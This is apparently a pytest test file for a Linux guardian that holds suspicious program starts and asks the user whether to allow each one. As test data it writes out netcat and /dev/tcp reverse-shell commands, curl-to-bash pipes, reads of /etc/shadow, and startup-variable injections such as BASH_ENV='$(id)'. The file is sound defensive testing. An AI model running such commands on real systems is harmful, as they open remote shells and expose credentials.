"""Commands kept waiting before they start: what is asked, and what each answer does."""
# ruff: noqa: S108 - temp paths are the subject

from __future__ import annotations

import json
import os
import socket
import subprocess
import tempfile
import time
from pathlib import Path

import pytest

from aegisx_api.protect.chain import event_findings
from aegisx_api.protect.config import ProtectConfig
from aegisx_api.protect.daemon import Guardian, PopupAnswer, Popups, read_events
from aegisx_api.protect.gate import Feeders, GateClient, Request, feeding
from aegisx_api.protect.procscan import Finding

GONE = 4_000_000


def ask(argv: list[str], file: str = "", **data: object) -> Request:
    return Request.parse({"id": 7, "pid": GONE + 1, "ppid": GONE, "uid": os.geteuid(),
                          "file": file or f"/usr/bin/{argv[0]}", "asked": file, "argv": argv,
                          **data})


@pytest.fixture
def guardian(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Guardian:
    for name in ("XDG_CONFIG_HOME", "XDG_STATE_HOME", "XDG_DATA_HOME"):
        monkeypatch.setenv(name, str(tmp_path / name.lower()))
    popups = Popups(enabled=False)
    popups.notify_send = "/bin/false"  # "a desktop is there"; show() is replaced below
    shown: list[dict[str, object]] = []

    def show(title: str, body: str, *, context: dict[str, object] | None = None,
             **_: object) -> bool:
        shown.append(context or {})
        return True

    monkeypatch.setattr(popups, "show", show)
    made = Guardian(ProtectConfig(watch_dirs=[], temp_dirs=[]).validate(), popups=popups,
                    verbose=False)
    made.shown = shown  # type: ignore[attr-defined]
    return made


class FakeGate(GateClient):
    def __init__(self) -> None:
        super().__init__(lambda _r: None, Path("/nonexistent"))
        self.connected = True
        self.sent: list[tuple[int, str]] = []

    def answer(self, request_id: int, do: str, **_: object) -> bool:
        self.sent.append((request_id, do))
        return True


def held(guardian: Guardian, request: Request) -> FakeGate:
    verdict = guardian.judge_start(request)
    assert verdict is not None
    gate = FakeGate()
    guardian.gate = gate
    gate.held.put((request, verdict))
    assert guardian.drain_gate() == 1
    return gate


@pytest.mark.parametrize(("request_", "rule"), [
    (ask(["nc", "-e", "/bin/sh", "10.0.0.1", "9"], "/usr/bin/ncat"), "NETCAT_EXEC_SHELL_V1"),
    (ask(["/var/tmp/check"], "/var/tmp/check"), "PROC_EXEC_FROM_TEMP"),
    (ask(["/tmp/.x.sh"], "/tmp/.x.sh", shebang="/bin/sh"), "PROC_SCRIPT_HIDDEN_TEMP"),
    (ask(["head", "/etc/shadow"]), "CRED_SHADOW_READ"),
])
def test_dangerous_starts_are_held(guardian: Guardian, request_: Request, rule: str) -> None:
    verdict = guardian.judge_start(request_)
    assert verdict is not None and rule in [f.rule_id for f in verdict.findings]


@pytest.mark.parametrize("request_", [
    ask(["ls", "/tmp"]), ask(["python3", "-c", "import base64"]), ask(["sh"], stdin_pipe=True),
    ask(["rm", "-rf", "build"]), ask(["/tmp/ok.sh"], "/tmp/ok.sh", shebang="/bin/bash"),
])
def test_ordinary_starts_pass(guardian: Guardian, request_: Request) -> None:
    assert guardian.judge_start(request_) is None


def test_a_program_built_here_passes_even_before_the_main_loop_knows(guardian: Guardian) -> None:
    assert guardian.judge_start(
        ask(["ld", "-o", "/tmp/axg/hello", "a.o"], "/usr/bin/ld.bfd")) is None
    assert guardian.judge_start(ask(["/tmp/axg/hello"], "/tmp/axg/hello")) is None


def test_monitor_mode_never_holds(guardian: Guardian) -> None:
    guardian.responder.arm = False
    assert guardian.judge_start(ask(["nc", "-e", "/bin/sh", "10.0.0.1", "9"])) is None


@pytest.mark.parametrize(("press", "sent", "kind"), [
    ("allow", "allow", "exec_allowed"), ("deny", "deny", "exec_refused"),
    ("closed", "deny", "exec_refused"),
])
def test_each_answer_reaches_the_kernel(
        guardian: Guardian, press: str, sent: str, kind: str) -> None:
    gate = held(guardian, ask(["/var/tmp/check"], "/var/tmp/check"))
    context = guardian.shown[0]  # type: ignore[attr-defined]
    assert context["kind"] == "waiting" and gate.sent == []  # nothing decided for the user
    guardian.handle_answer(PopupAnswer(press, context))
    guardian.handle_answer(PopupAnswer("allow", context))  # a second click changes nothing
    assert gate.sent == [(7, sent)]
    assert read_events(1)[-1]["kind"] == kind


def test_the_same_command_is_not_asked_again_after_yes(guardian: Guardian) -> None:
    request = ask(["/var/tmp/check"], "/var/tmp/check")
    held(guardian, request)
    guardian.handle_answer(PopupAnswer("allow", guardian.shown[0]))  # type: ignore[attr-defined]
    assert guardian.judge_start(ask(["/var/tmp/check"], "/var/tmp/check", pid=GONE + 5)) is None
    assert guardian._user_allowed(GONE + 1)


def test_yes_to_one_download_is_not_yes_to_another(
        guardian: Guardian, monkeypatch: pytest.MonkeyPatch) -> None:
    def fed_by(url: str) -> None:
        monkeypatch.setattr("aegisx_api.protect.daemon.feeding", lambda *_: Finding(
            "PIPE_DOWNLOAD_TO_SHELL", 75, "behavior", f"curl {url} | bash"))

    fed_by("http://a/good")
    held(guardian, ask(["bash"], stdin_pipe=True))
    guardian.handle_answer(PopupAnswer("allow", guardian.shown[0]))  # type: ignore[attr-defined]
    assert guardian.judge_start(ask(["bash"], stdin_pipe=True, pid=GONE + 5)) is None
    fed_by("http://b/evil")
    assert guardian.judge_start(ask(["bash"], stdin_pipe=True, pid=GONE + 6)) is not None


def test_yes_to_a_file_ends_when_the_file_changes(guardian: Guardian) -> None:
    with tempfile.TemporaryDirectory(prefix="axg", dir="/tmp") as folder:
        tool = Path(folder, "tool")
        tool.write_text("one")
        held(guardian, ask([str(tool)], str(tool)))
        guardian.handle_answer(
            PopupAnswer("allow", guardian.shown[0]))  # type: ignore[attr-defined]
        assert guardian.judge_start(ask([str(tool)], str(tool), pid=GONE + 5)) is None
        tool.unlink()
        tool.write_text("two")
        assert guardian.judge_start(ask([str(tool)], str(tool), pid=GONE + 6)) is not None


@pytest.mark.parametrize(("argv", "sent"), [
    (["head", "/etc/shadow"], "allow"), (["nc", "-e", "/bin/sh", "10.0.0.1", "9"], "deny")])
def test_nobody_answers(guardian: Guardian, argv: list[str], sent: str) -> None:
    gate = held(guardian, ask(argv))
    request, verdict, _ = guardian.gate_waiting[7]
    guardian.gate_waiting[7] = (request, verdict, 0.0)
    guardian.drain_gate()
    assert gate.sent == [(7, sent)]


def test_a_held_command_that_ends_is_forgotten(guardian: Guardian) -> None:
    gate = held(guardian, ask(["head", "/etc/shadow"]))
    gate.gone.put(7)
    guardian.drain_gate()
    assert guardian.gate_waiting == {} and gate.sent == []


def test_who_feeds_a_waiting_shell() -> None:
    shell = subprocess.Popen(  # base64 stays alive: its input never ends
        ["/bin/bash", "-c", "sleep 5 | base64 -d | sleep 5"], start_new_session=True)
    try:
        time.sleep(0.2)
        found = feeding(ask(["sh"], stdin_pipe=True, ppid=shell.pid))
        assert found is not None and found.rule_id == "PIPE_DECODE_TO_SHELL"
        assert feeding(ask(["sh", "x.sh"], stdin_pipe=True, ppid=shell.pid)) is None
    finally:
        os.killpg(shell.pid, 9)
        shell.wait()


def test_a_feeder_that_is_already_gone_is_still_known() -> None:
    read, write = os.pipe()
    try:  # this process stands for both ends: curl's stdout, then the shell's stdin
        feeders = Feeders()
        curl = subprocess.Popen(["/usr/bin/sleep", "5"], stdout=write)
        feeders.note(ask(["curl", "http://127.0.0.1/x"], pid=curl.pid))
        curl.kill()
        curl.wait()
        shell = subprocess.Popen(["/usr/bin/sleep", "5"], stdin=read)
        found = feeding(ask(["bash"], stdin_pipe=True, pid=shell.pid), feeders)
        other = feeding(ask(["bash"], stdin_pipe=True, pid=os.getpid()), feeders)
        shell.kill()
        shell.wait()
    finally:
        os.close(read)
        os.close(write)
    assert found is not None and found.rule_id == "PIPE_DOWNLOAD_TO_SHELL"
    assert other is None


def test_a_broken_rule_lets_programs_start() -> None:
    with tempfile.TemporaryDirectory() as folder:
        address = Path(folder, "gate.sock")
        server = socket.socket(socket.AF_UNIX)
        server.bind(str(address))
        server.listen()
        server.settimeout(5)

        def broken(_request: Request) -> None:
            raise RuntimeError("rule")

        client = GateClient(broken, address)
        client.start()
        peer, _ = server.accept()
        peer.settimeout(5)
        peer.sendall(b"not json\n" + json.dumps(
            {"id": 3, "pid": 1, "ppid": 1, "uid": 1, "argv": ["x"]}).encode() + b"\n")
        assert json.loads(peer.recv(200)) == {"id": 3, "do": "allow"}
        client.close()
        peer.close()
        server.close()


def test_a_question_about_an_ended_program_turns_into_a_report(
        guardian: Guardian, monkeypatch: pytest.MonkeyPatch) -> None:
    context: dict[str, object] = {"kind": "process", "pid": GONE, "start_ticks": 1, "name": "id",
                                  "reason": "r", "details": ""}

    def withdraw(stale: object) -> int:
        return int(stale(context))  # type: ignore[operator]

    monkeypatch.setattr(guardian.popups, "withdraw_where", withdraw)
    guardian.replace_ended()
    assert [c["kind"] for c in guardian.shown] == ["process-done"]  # type: ignore[attr-defined]


def test_search_paths_into_temp_folders(guardian: Guardian) -> None:
    def rules(env: dict[str, str]) -> list[str]:
        event = ask(["id"], "/usr/bin/id", env=env).event()
        return [f.rule_id for f in event_findings(event)]

    with tempfile.TemporaryDirectory(prefix="axg", dir="/tmp") as folder:
        assert rules({"LD_LIBRARY_PATH": folder}) == ["CONTEXT_SEARCH_PATH_TEMP"]
        assert rules({"PYTHONPATH": folder}) == ["CONTEXT_SEARCH_PATH_TEMP"]
        Path(folder, "mylib.so").touch()  # a library of one's own replaces nothing
        assert rules({"LD_LIBRARY_PATH": folder}) == ["CONTEXT_SEARCH_PATH_TEMP"]
        Path(folder, "libc.so.6").touch()
        assert rules({"LD_LIBRARY_PATH": folder}) == ["LIBRARY_SHADOWED_FROM_TEMP"]
        assert guardian.judge_start(ask(["id"], env={"LD_LIBRARY_PATH": folder})) is not None
        Path(folder, "sitecustomize.py").touch()
        assert rules({"PYTHONPATH": folder}) == ["LIBRARY_SHADOWED_FROM_TEMP"]
    assert rules({"LD_LIBRARY_PATH": "/tmp/.mount_App1/usr/lib:/usr/lib"}) == []


def test_a_link_elsewhere_to_a_script_in_a_temp_folder(guardian: Guardian) -> None:
    with tempfile.TemporaryDirectory(prefix="axg", dir="/tmp") as folder, \
            tempfile.TemporaryDirectory(dir=Path.home()) as home:
        script, link = Path(folder, "real.sh"), Path(home, "vlink")
        script.write_text("#!/bin/sh\nid\n")
        link.symlink_to(script)
        verdict = guardian.judge_start(ask([str(link)], str(script), asked=str(link),
                                           shebang="/bin/sh"))
    assert verdict is not None and verdict.findings[0].rule_id == "PROC_SCRIPT_TEMP_LINK"


def test_variables_that_make_a_program_run_a_file_first(guardian: Guardian) -> None:
    def rules(program: str, argv0: str = "", **env: str) -> list[str]:
        event = ask([argv0 or program, "-c", "true"], f"/usr/bin/{program}", env=env).event()
        return [f.rule_id for f in event_findings(event)]

    asked, noted = ["STARTUP_CODE_FROM_TEMP"], ["CONTEXT_STARTUP_TEMP"]
    with tempfile.TemporaryDirectory(prefix="axg", dir="/tmp") as folder, \
            tempfile.TemporaryDirectory(dir=Path.home()) as home:
        hook, link = Path(folder, "hook"), Path(home, "link")
        assert rules("bash", BASH_ENV=str(hook)) == noted  # nothing there to run
        hook.touch()
        link.symlink_to(hook)
        for value in (str(hook), f"/usr/..{hook}", f"/{hook}", str(link), "$(id)"):
            assert rules("bash", BASH_ENV=value) == asked, value
        assert rules("bash", "sh", BASH_ENV=str(hook)) == []  # called as sh, bash ignores it
        assert rules("ls", BASH_ENV=str(hook)) == []
        assert rules("bash", "sh", ENV=str(hook)) == asked
        assert rules("bash", ENV="production") == []
        assert rules("python3.14", PYTHONSTARTUP=str(hook)) == asked
        assert rules("perl", PERL5OPT=f"-I{folder} -Mevil") == asked
        assert rules("ruby", RUBYOPT=f"-r{hook}") == asked
        assert rules("node-22", NODE_OPTIONS=f"--require {hook}") == asked
        assert rules("node-22", NODE_OPTIONS="--max-old-space-size=4096 --cpu-prof-dir=/tmp") == []
        assert rules("java", JAVA_TOOL_OPTIONS=f"-javaagent:{hook}") == asked
        assert rules("java", JAVA_TOOL_OPTIONS="-Djava.io.tmpdir=/tmp") == []
        verdict = guardian.judge_start(ask(["bash", "-c", "true"], "/usr/bin/bash",
                                           env={"BASH_ENV": str(hook)}))
        assert verdict is not None and verdict.score >= 60
        Path(folder, "json.py").touch()  # takes the place of Python's own module
        assert rules("python3.14", PYTHONPATH=folder) == ["LIBRARY_SHADOWED_FROM_TEMP"]
    assert rules("bash", BASH_ENV="/usr/share/lmod/lmod/init/bash") == []


def test_padding_does_not_hide_a_command(guardian: Guardian) -> None:
    shell = "bash -i >& /dev/" + "tcp/127.0.0.1/9 0>&1"
    for junk in (": " + "x" * 9000 + "; ", "true; " * 3000, "echo hello\n" * 9000):
        for text in (junk + shell, junk + shell + "; " + junk[:20000]):
            started = time.monotonic()
            verdict = guardian.judge_start(ask(["bash", "-c", text], "/usr/bin/bash"))
            assert verdict is not None and verdict.score >= 90, junk[:20]
            assert time.monotonic() - started < 3
    verdict = guardian.judge_start(ask(["nc", *["-v"] * 400, "-e", "/bin/sh", "h", "9"],
                                       "/usr/bin/ncat"))
    assert verdict is not None and verdict.score >= 90


def test_a_slow_judgement_asks_the_gate_for_more_time(tmp_path: Path) -> None:
    server = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
    server.bind(str(tmp_path / "gate.sock"))
    server.listen(1)
    server.settimeout(5)

    def slowly(_request: Request) -> None:
        time.sleep(0.6)

    client = GateClient(slowly, tmp_path / "gate.sock")
    client.start()
    link, _ = server.accept()
    link.settimeout(5)
    link.sendall(b'{"id": 3, "pid": 1, "ppid": 1, "uid": 1000, "argv": ["id"]}\n')
    got = b""
    while got.count(b"\n") < 2:
        got += link.recv(4096)
    assert [json.loads(x)["do"] for x in got.splitlines()] == ["wait", "allow"]
    client.close()
    link.close()
    server.close()
